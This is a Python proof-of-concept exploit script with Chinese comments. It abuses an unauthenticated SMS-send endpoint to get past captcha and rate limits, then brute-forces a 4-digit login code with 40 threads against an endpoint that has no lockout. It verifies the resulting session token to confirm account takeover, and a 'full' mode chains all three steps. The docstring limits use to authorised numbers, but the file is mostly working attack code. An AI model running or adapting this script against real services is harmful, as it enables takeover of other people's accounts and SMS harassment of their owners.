#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
/api/sms/send 未鉴权、免图形码下发登录短信 → 绕过 /api/v1/sendsms 的图形码与频控，
再以 4 位 smscode 零锁定枚举完成账号接管。

链路：
  POST /api/sms/send   mobile=<已注册号>&event=login            -> 200 {"msg":"发送成功"}
  POST /api/v1/sms_login mobile=<已注册号>&smscode=NNNN          -> 200 {"msg":"登录成功","data":{"token":...}}
  GET  /api/v1/my      header: token                            -> 200 {"data":{"uid":...,"mobile":...}}

前提：
  1) 目标可达、匿名可打（无需 token / Cookie / 图形码）；
  2) 手机号已注册（未注册号在 /api/v1/sendsms type=login 会回「请先注册。」，本接口行为需自测）；
  3) 请求走 HTTP/1.1（部分 ALB 对 HTTP/2 会直接 RST）；
  4) 本机有代理时必须直连（trust_env=False + proxies 置空 / curl --noproxy '*'）。

用法：
  python3 sms_send_unauth_bypass.py send  https://<HOST> <MOBILE>
  python3 sms_send_unauth_bypass.py brute https://<HOST> <MOBILE> 0 10000 40
  python3 sms_send_unauth_bypass.py my    https://<HOST> <MOBILE> <TOKEN>
  python3 sms_send_unauth_bypass.py full  https://<HOST> <MOBILE>     # 一把跑完并复核

安全边界：只对自建/授权号码用；每条验证只发 1-2 条，避免真实短信成本与骚扰。
"""
import concurrent.futures
import json
import sys
import threading
import time

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0 Safari/537.36")

_local = threading.local()


def sess():
    s = getattr(_local, "s", None)
    if s is None:
        s = requests.Session()
        s.trust_env = False                      # 忽略环境代理，避免 Host 分流假阴性
        s.proxies = {"http": None, "https": None}
        s.headers["User-Agent"] = UA
        _local.s = s
    return s


def send_sms(base, mobile, event="login"):
    """Step0：免鉴权下发登录短信。命中判据 = code 200 / 「发送成功」。"""
    r = sess().post(base.rstrip("/") + "/api/sms/send",
                    data={"mobile": mobile, "event": event}, timeout=15)
    print("[send] http=%s body=%s" % (r.status_code, r.text[:300]), flush=True)
    try:
        j = r.json()
        ok = str(j.get("code")) == "200" and "发送成功" in str(j.get("msg"))
    except Exception:
        ok = False
    print("[send] 判定: %s" % ("OK 已建登录码 / 无图形码 / 无鉴权" if ok else "未命中，查 event 参数与号码是否注册"), flush=True)
    return ok, r


def brute(base, mobile, start=0, end=10000, workers=40):
    """Step1：枚举 4 位 smscode。命中判据 = 响应不再含「验证码错误/不正确」。"""
    found = threading.Event()
    stats = {"err": 0, "other": 0, "net": 0}
    lock = threading.Lock()
    t0 = time.time()

    def one(i):
        if found.is_set():
            return None
        code = "%04d" % i
        try:
            r = sess().post(base.rstrip("/") + "/api/v1/sms_login",
                            data={"mobile": mobile, "smscode": code}, timeout=10)
            t = r.text
            hit = ("验证码错误" not in t) and ("验证码不正确" not in t)
            with lock:
                stats["other" if hit else "err"] += 1
            if hit:
                found.set()
                return (code, r.status_code, t[:600])
            return None
        except Exception:
            with lock:
                stats["net"] += 1
            return None

    hit = None
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        futs = [ex.submit(one, i) for i in range(start, end)]
        for f in concurrent.futures.as_completed(futs):
            r = f.result()
            if r:
                hit = r
                break
    dt = time.time() - t0
    print(json.dumps({"mobile": mobile, "range": [start, end], "workers": workers,
                      "seconds": round(dt, 1),
                      "rps": round((end - start) / max(dt, 0.01), 1),
                      "stats": stats, "hit": hit and hit[0]},
                     ensure_ascii=False), flush=True)
    if not hit:
        return None
    # 打印但不落盘 token 原值
    print("[brute] HIT smscode=%s http=%s body=%s" % (hit[0], hit[1], hit[2]), flush=True)
    try:
        return json.loads(hit[2])["data"]["token"]
    except Exception:
        return None


def verify(base, token, mobile):
    """Step2：确认 token 是完整会话（这一步才叫接管成立）。"""
    r = sess().get(base.rstrip("/") + "/api/v1/my",
                   headers={"token": token}, timeout=15)
    print("[my] http=%s body=%s" % (r.status_code, r.text[:400]), flush=True)
    try:
        d = r.json().get("data") or {}
        ok = str(d.get("mobile")) == str(mobile)
        print("[my] %s uid=%s mobile=%s" % ("接管成立" if ok else "会话不匹配", d.get("uid"), d.get("mobile")), flush=True)
        return ok
    except Exception:
        return False


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "send"
    base, mobile = sys.argv[2], sys.argv[3]
    if mode == "send":
        send_sms(base, mobile)
    elif mode == "brute":
        s, e, w = (int(sys.argv[4]), int(sys.argv[5]), int(sys.argv[6])) if len(sys.argv) > 6 else (0, 10000, 40)
        tok = brute(base, mobile, s, e, w)
        if tok:
            verify(base, tok, mobile)
    elif mode == "my":
        verify(base, sys.argv[4], mobile)
    elif mode == "full":
        ok, _ = send_sms(base, mobile)
        if ok:
            time.sleep(1.0)
            tok = brute(base, mobile, 0, 10000, 40)
            if tok:
                verify(base, tok, mobile)
